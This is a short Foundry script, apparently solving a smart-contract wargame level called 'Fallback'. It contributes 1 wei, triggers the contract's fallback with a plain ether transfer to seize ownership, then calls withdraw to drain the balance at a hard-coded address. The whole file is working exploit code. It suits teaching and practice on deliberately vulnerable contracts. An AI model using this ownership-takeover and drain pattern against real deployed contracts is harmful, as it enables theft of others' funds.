// SPDX-License-Identifier: SEE LICENSE IN LICENSE
pragma solidity ^0.8.0;

import {Fallback} from "../src/Fallback.sol";
import "forge-std/script.sol";
import "forge-std/console.sol";

contract FallbackScript is Script {
    Fallback public fallbackScript = Fallback(payable(0x45FaBBb6d602c02A9DB21276E792d57d8Bb7FC8c));

    function run() public {
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));

        fallbackScript.contribute{value: 1 wei}();

        (bool success, ) = address(fallbackScript).call{value: 1 wei}("");
        require(success, "call failed");

        console.log("new Owner of the contract:", fallbackScript.owner());
        console.log("my Address: ", vm.envAddress("MY_ADDRESS"));

        fallbackScript.withdraw();

        vm.stopBroadcast();
    }
}
